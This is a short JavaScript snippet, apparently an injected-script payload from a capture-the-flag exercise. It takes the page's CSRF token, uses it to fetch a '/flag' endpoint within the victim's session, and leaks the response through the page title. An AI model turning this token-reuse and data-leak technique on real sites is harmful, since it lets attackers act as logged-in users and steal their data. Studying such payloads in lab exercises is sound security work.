(async()=>{try{
  const m=document.querySelector('meta[name="csrf-token"]');
  const tok=m?m.content:'NOMETA';
  const r=await fetch('/flag',{headers:{'X-CSRF-Token':tok}});
  const b=await r.text();
  document.title='FLAGSTART|'+r.status+'|'+b+'|FLAGEND';
}catch(e){document.title='PAYERR:'+((e&&e.message)||e);}})();
